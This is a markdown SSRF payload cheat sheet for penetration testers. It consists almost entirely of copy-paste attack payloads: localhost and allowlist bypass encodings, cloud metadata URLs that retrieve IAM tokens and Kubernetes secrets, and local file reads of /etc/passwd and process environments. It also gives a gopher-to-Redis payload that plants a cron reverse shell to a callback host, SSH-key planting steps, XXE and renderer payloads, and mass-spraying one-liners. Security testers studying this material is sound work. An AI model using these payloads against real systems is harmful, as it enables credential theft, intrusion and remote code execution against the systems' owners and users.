# Payloads & Cheat Sheet

Copy-paste library. Replace `‹…›` with your values: `‹your-collab›` = your interactsh/
Collaborator domain, `‹your-host›` = your logging/redirect server, `‹ID›` = a unique
marker per injection point, `‹ROLE›`/`‹port›`/etc. as noted. **Use your own
infrastructure only.** Payloads are scoped and safe-by-default (benign markers, own-host
callbacks); keep them that way in client work.

Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal.

---

## 0. First-contact probes (fire these first)

```
http://‹ID›.‹your-collab›/probe                     # OOB confirm (watch DNS + HTTP)
http://169.254.169.254/                             # AWS/Azure/DO metadata reach
http://metadata.google.internal/                    # GCP (needs header, see below)
http://127.0.0.1/            http://[::1]/           # loopback
file:///etc/passwd                                  # local read if scheme allowed
```

## 1. Localhost / internal address forms (denylist bypass)

```
127.0.0.1   localhost   0.0.0.0   0   127.1   127.0.1   127.0.0.0
2130706433            # dec 127.0.0.1
0177.0.0.1            # octal
0x7f000001  0x7f.0x0.0x0.0x1       # hex
0177.0.0.0x1  0x7f.0.0.1           # mixed base
45080379393           # dword overflow → 127.0.0.1
[::1]  [::]  [0:0:0:0:0:0:0:1]  [0000::1]
[::ffff:127.0.0.1]  [::ffff:7f00:1]  [0:0:0:0:0:ffff:127.0.0.1]
①②⑦.⓪.⓪.①   169。254。169。254       # unicode digits / ideographic dots
# metadata IP, encoded:
2852039166   0xA9FEA9FE   [::ffff:a9fe:a9fe]   169.254.169.254.nip.io
```

## 2. Allowlist / parser-confusion (target 169.254.169.254, swap as needed)

```
http://allowed.com@169.254.169.254/
http://allowed.com@@169.254.169.254/
http://169.254.169.254#@allowed.com/
http://169.254.169.254#.allowed.com/
http://allowed.com\@169.254.169.254/
http://169.254.169.254\.allowed.com/
http://allowed.com&@169.254.169.254#@allowed.com
http:169.254.169.254/   http:/169.254.169.254/   http:////169.254.169.254/   //169.254.169.254/
http://allowed.com%09@169.254.169.254/              # tab
http://169.254.169.254%0d%0a.allowed.com/           # CRLF
http://evil.com%E2%80%A8allowed.com/                # U+2028 line-sep (regex ^allowed$ bypass)
http://169%C2%AD.254.169.254/                       # soft-hyphen normalizes out
http://169.254.169.254.allowed.com/                 # suffix allowlist (if you own/point DNS)
http://allowed.com.‹your-domain›/                   # substring allowlist
http://169.254.169.254./                            # trailing dot
# PHP filter_var/parse_url:
0://169.254.169.254:80;http://allowed.com:80/       http://test???169.254.169.254/
```

## 3. Redirect & rebinding (beats string checks)

```
# open redirect on allowed host:
https://allowed.com/redirect?to=http://169.254.169.254/latest/meta-data/
# self-hosted redirector (your server returns 302/307 → internal)
http://‹your-host›/go
# preserve method+body (IMDSv2 PUT, gopher bodies) with 307/308:
https://307.r3dir.me/--to/?url=http://169.254.169.254/latest/meta-data/
# DNS rebinding:
http://make-1.2.3.4-rebind-169.254-169.254-rr.1u.ms/latest/meta-data/
# your-name → internal:
http://127.0.0.1.nip.io/   http://localtest.me/   http://anything.localhost/
```

## 4. Cloud metadata (see `04` for full)

```
# AWS IMDSv1:
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/‹ROLE›
http://169.254.169.254/latest/user-data
http://169.254.169.254/latest/dynamic/instance-identity/document
# AWS IMDSv2 (need method+header control, or 307 redirect):
PUT  http://169.254.169.254/latest/api/token      -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
GET  http://169.254.169.254/latest/meta-data/...  -H 'X-aws-ec2-metadata-token: ‹TOKEN›'
# ECS/Lambda:
http://169.254.170.2/v2/credentials/‹UUID›        file:///proc/self/environ
# GCP (header required):
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token   -H 'Metadata-Flavor: Google'
http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=json                  -H 'Metadata-Flavor: Google'
# Azure (header required):
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/   -H 'Metadata: true'
# others:
http://100.100.100.200/latest/meta-data/          # Alibaba
http://192.0.0.192/opc/v1/instance/               # Oracle
http://169.254.169.254/metadata/v1.json           # DigitalOcean
# kubernetes (in-pod):
file:///var/run/secrets/kubernetes.io/serviceaccount/token
https://kubernetes.default.svc/api/v1/namespaces/‹ns›/secrets   -H 'Authorization: Bearer ‹token›'
http://‹node›:10255/pods                           https://‹node›:10250/pods
```

## 5. Scheme pivots

```
file:///etc/passwd   file:///proc/self/environ   file://\\/\\/etc/passwd
netdoc:///etc/passwd                               # Java
jar:http://127.0.0.1!/   jar:https://169.254.169.254!/   # Java blind
dict://127.0.0.1:6379/INFO     dict://127.0.0.1:11211/stats
ftp://‹your-host›:‹port›/      tftp://‹your-host›:‹port›/PACKET
ldap://localhost:11211/%0astats%0aquit
gopher://127.0.0.1:6379/_‹url-encoded-redis›       # see §6
```

## 6. gopher one-liners (generate exact encoding with Gopherus)

```
# Redis cron reverse shell (schematic; url-encode CRLF as %0d%0a):
gopher://127.0.0.1:6379/_flushall%0d%0aset%20x%20%22%5Cn%5Cn*/1%20*%20*%20*%20*%20/bin/bash%20-c%20'bash%20-i%20>&%20/dev/tcp/‹your-host›/‹port›%200>&1'%5Cn%5Cn%22%0d%0aconfig%20set%20dir%20/var/spool/cron/%0d%0aconfig%20set%20dbfilename%20root%0d%0asave%0d%0a
# Redis SSH key:  set dir /root/.ssh/ ; dbfilename authorized_keys ; set x "<pubkey>" ; save
# SMTP send mail:
gopher://127.0.0.1:25/_HELO%20x%0d%0aMAIL%20FROM:<a@‹you›>%0d%0aRCPT%20TO:<v@target>%0d%0aDATA%0d%0aSubject:x%0d%0a%0d%0abody%0d%0a.%0d%0aQUIT%0d%0a
# FastCGI PHP RCE / MySQL / Postgres: use `gopherus --exploit fastcgi|mysql|postgresql`
```

## 7. Renderer / parser payloads

```html
<!-- HTML→PDF/image (in-band read) -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="1000" height="1000"></iframe>
<iframe src="file:///etc/passwd" width="1000" height="1000"></iframe>
<script>fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/').then(r=>r.text()).then(t=>document.write(t))</script>
<!-- HTML→PDF blind (point at OAST) -->
<img src="http://‹ID›.‹your-collab›/"><link rel=stylesheet href="http://‹ID›.‹your-collab›/">
```
```xml
<!-- SVG remote fetch -->
<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="http://169.254.169.254/latest/meta-data/" width="1000" height="1000"/></svg>
<!-- XXE → SSRF -->
<!DOCTYPE r [ <!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]><r>&x;</r>
<!-- XXE blind param-entity OOB -->
<!DOCTYPE r [ <!ENTITY % p SYSTEM "http://‹ID›.‹your-collab›/x"> %p; ]>
<!-- OOXML external relationship -->
<Relationship Id="r1" Target="http://169.254.169.254/latest/meta-data/" TargetMode="External"/>
```
```
# ImageMagick MVG/MSL (upload as .svg/.mvg)
push graphic-context
image over 0,0 0,0 'url:http://169.254.169.254/latest/meta-data/'
pop graphic-context
# ffmpeg .m3u8
#EXTM3U
#EXTINF:1.0
http://169.254.169.254/latest/meta-data/
# spreadsheet server-side formula
=WEBSERVICE("http://169.254.169.254/latest/meta-data/")
```

## 8. Header-based

```
Host: ‹your-host›
X-Forwarded-Host: 169.254.169.254
X-Forwarded-For: 127.0.0.1
Referer: http://169.254.169.254/latest/meta-data/
Forwarded: host=169.254.169.254
```

## 9. One-liners for scale (your scope only)

```bash
# spray a param with an OOB canary across collected URLs:
cat urls.txt | qsreplace 'http://‹ID›.‹your-collab›/FUZZ' | while read u; do curl -skm10 "$u" >/dev/null; done
# then watch interactsh-client / Collaborator for hits tagged by subdomain.

# ffuf an internal port scan through an in-band SSRF sink:
ffuf -w ports.txt -u 'https://target/fetch?url=http://127.0.0.1:FUZZ/' -mr 'open|refused' -t 10

# SSRFmap from a saved Burp request (param `url`), run redis+portscan modules:
python3 ssrfmap.py -r req.txt -p url -m redis,portscan
```

## 10. Minimal, safe PoC values (for client demos)

```
http://‹ID›.‹your-collab›/poc                         # proves fetch, leaks nothing
http://169.254.169.254/latest/meta-data/ami-id         # proves metadata reach, non-sensitive
aws sts get-caller-identity                            # proves creds work, no data touched
```

> ⚑ A grep/scanner "hit" or a reflected URL in an error is a *lead*, not a finding.
> Confirm the OOB callback (or the in-band internal content) before reporting, and keep
> every callback on your own infrastructure.
